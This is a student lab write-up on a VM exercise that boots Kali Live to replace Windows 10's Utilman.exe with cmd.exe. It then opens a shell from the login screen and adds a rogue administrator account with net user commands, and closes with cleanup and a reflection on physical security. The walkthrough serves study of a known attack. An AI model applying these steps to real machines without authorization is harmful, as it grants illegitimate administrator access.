## Kali Live on Windows Machine
For this week, we installed a Windows 10 ISO to be used on a VMWare Workstation along with a Kali Linux Live Server to change the Windows Machine in a hypothetical physical environment. This meaning that the Kali Linux Live Server would be booted onto a USB Drive and physically connected to a Windows Server to make changes to it live.

Once you open the Windows 10 Server in VMWare Workstation, `connect` your Kali Linux Server via the CD/ROM Slot within the VMWare Settings.

After restarting/booting up your Windows 10 box, spam `F2` to get tot hen Boot Menu. From here you can switch over to the Boot tab to change the order of the devices. Making the `CD/ROM` be at the top for Boot Order.

![image](https://github.com/seabar24/SEC-335/assets/71162295/fa69e28b-0e86-409b-9107-3beeb32c87cd)

Once done, hit `F10` and continue to boot to your Kali Live Server.

![image](https://github.com/seabar24/SEC-335/assets/71162295/8f121262-1c41-4f2e-bb62-93946e7a6c9e)

From here, you should see your unmounted Windows Hard Disk in the Kali Linux Server.

![image](https://github.com/seabar24/SEC-335/assets/71162295/9d1b7cf5-6933-4a09-a85c-4b7767f459ce)

Opening a terminal and running the following command, we can confirm which Partition the Hard Disk is on to make changes to the Windows Server:
```
fdisk -l
```

![image](https://github.com/seabar24/SEC-335/assets/71162295/9fc98c12-ec83-490f-94b7-daacacf4c613)

We'll also making a new directory to mount the Hard Disk to in order to make the changes.

Running the following command will mount a partition to a directory:
```
mount /path/to/partition /path/to/directory
```

![image](https://github.com/seabar24/SEC-335/assets/71162295/f74283d0-839e-4d9b-b215-479701ca866e)

From here, we are going to change the `Utilman.exe` executable to some other name. And copy over the `cmd.exe` directory to the new `Utilman.exe`.

![image](https://github.com/seabar24/SEC-335/assets/71162295/c32c63f6-5442-42e2-9326-bf12f90d35c6)

Now restarting and unmounting the Kali Linux Live Server will start the Windows 10 Server. But if we hit a `Crtl + U` or use the `Ease of Access` button on the login screen. We can open the CMD from the login!

![image](https://github.com/seabar24/SEC-335/assets/71162295/3e4b586d-966f-4318-9e38-db7b375f7d63)

Within our new CMD, we can run the following commands to make our own user and make them an Administrator on the Windows Server:
```
net user <username> <password> /add
net localgroup Administrators <username> /add
```

Once restarting, we can see the new user we created called `Kali`:

![image](https://github.com/seabar24/SEC-335/assets/71162295/2af55c3d-4d0c-4667-8432-ea5e783d79da)

Then we cleaned up by remounting the Kali Live Server and repeated mounting the Windows Server to a directory to revert `Utilman.exe` back from whatever we named it. In my case it was changed to `Utilperson.exe`.

## Linux/Windows Commands
Checks for Hard Disk Partitions on a Kali Linux Server:
```
fdisk -l
```

Mounts a partition to a directory:
```
mount /path/to/partition /path/to/directory
```

Adds a new user in Windows CMD:
```
net user <username> <password> /add
```

Makes a user in Windows Administrator in CMD:
```
net localgroup Administrators <username> /add
```
## Reflection

Overall this lab was very simple and straightforward, but that almost makes it scarier. To think with such a simple exploit, you can gain Administrative privileges to a Windows Server like that via physical means. It's no reason why even in Cyber security, physical security is also heavily emphasized to prevent attacks such as this. 